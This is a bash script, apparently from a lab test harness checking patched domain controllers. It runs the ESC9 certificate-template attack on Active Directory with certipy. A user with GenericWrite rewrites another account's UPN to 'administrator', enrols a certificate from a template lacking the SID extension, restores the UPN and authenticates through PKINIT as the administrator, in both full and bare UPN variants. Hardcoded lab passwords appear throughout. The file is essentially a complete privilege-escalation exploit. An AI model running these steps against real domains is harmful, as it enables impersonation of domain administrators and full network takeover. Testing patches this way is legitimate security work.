#!/bin/bash
# 26-707.sh <tag> - ESC9 full-UPN flow on the patched pair. Caller sets SCBE.
set -u
export PATH=$HOME/.local/bin:$HOME/cep/bin:$PATH; unset KRB5CCNAME
TAG="${1:?tag}"
D=10.0.0.10; T=10.0.0.11
A=(-u alice@lab.local -p 'P@ssw0rd-alice' -dc-ip $D -ns $D)
say() { printf '\n[%s] ==== %s ====\n' "$(date +%H:%M:%S)" "$*"; }

say "0 templates and bob's current UPN ($TAG)"
certipy find "${A[@]}" -stdout 2>&1 | grep -E "Template Name.*ESC9" | tee templates-$TAG.txt
certipy account "${A[@]}" -user bob read 2>&1 | grep -E "userPrincipalName|sAMAccountName" | tee bob-before-$TAG.txt

say "1 alice sets bob's UPN to administrator@lab.local (GenericWrite)"
certipy account "${A[@]}" -user bob -upn 'administrator@lab.local' update 2>&1 | tee upn-set-$TAG.txt

say "2 request ESC9-NoSecExt as bob"
certipy req -u bob@lab.local -p 'P@ssw0rd-bob' -dc-ip $D -ns $D -target $T \
  -ca LAB-CA01-CA -template ESC9-NoSecExt -out esc9-fulllupn-$TAG 2>&1 | tee req-fulllupn-$TAG.txt

say "3 restore bob's UPN"
certipy account "${A[@]}" -user bob -upn 'bob@lab.local' update 2>&1 | tail -3 | tee upn-restore-$TAG.txt

say "4 certificate shape"
certipy cert -pfx esc9-fulllupn-$TAG.pfx -nokey -out esc9-fulllupn-$TAG.pem >/dev/null 2>&1
openssl x509 -in esc9-fulllupn-$TAG.pem -outform DER > esc9-fulllupn-$TAG.der 2>/dev/null
openssl x509 -in esc9-fulllupn-$TAG.pem -text -noout 2>&1 | sed -n '/Subject Alternative Name/,+3p' | tee shape-$TAG.txt
if xxd -p esc9-fulllupn-$TAG.der | tr -d '\n' | grep -q 06092b0601040182371902; then echo "SID_EXT=PRESENT" | tee -a shape-$TAG.txt; else echo "SID_EXT=ABSENT" | tee -a shape-$TAG.txt; fi

say "5 PKINIT ($TAG)"
KRB5CCNAME=/tmp/pfin/esc9-$TAG.ccache timeout 180 certipy auth -pfx esc9-fulllupn-$TAG.pfx \
  -dc-ip $D -ns $D 2>&1 | tee auth-$TAG.txt

say "6 bare-UPN variant: alice sets bob's UPN to administrator (no domain part)"
certipy account "${A[@]}" -user bob -upn 'administrator' update 2>&1 | tee upn-set-bare-$TAG.txt
certipy req -u bob@lab.local -p 'P@ssw0rd-bob' -dc-ip $D -ns $D -target $T \
  -ca LAB-CA01-CA -template ESC9-NoSecExt -out esc9-bareupn-$TAG 2>&1 | tee req-bareupn-$TAG.txt
certipy account "${A[@]}" -user bob -upn 'bob@lab.local' update 2>&1 | tail -3
KRB5CCNAME=/tmp/pfin/esc9bare-$TAG.ccache timeout 180 certipy auth -pfx esc9-bareupn-$TAG.pfx \
  -dc-ip $D -ns $D 2>&1 | tee auth-bareupn-$TAG.txt

echo "RESULT: ROW26_$TAG_DONE"
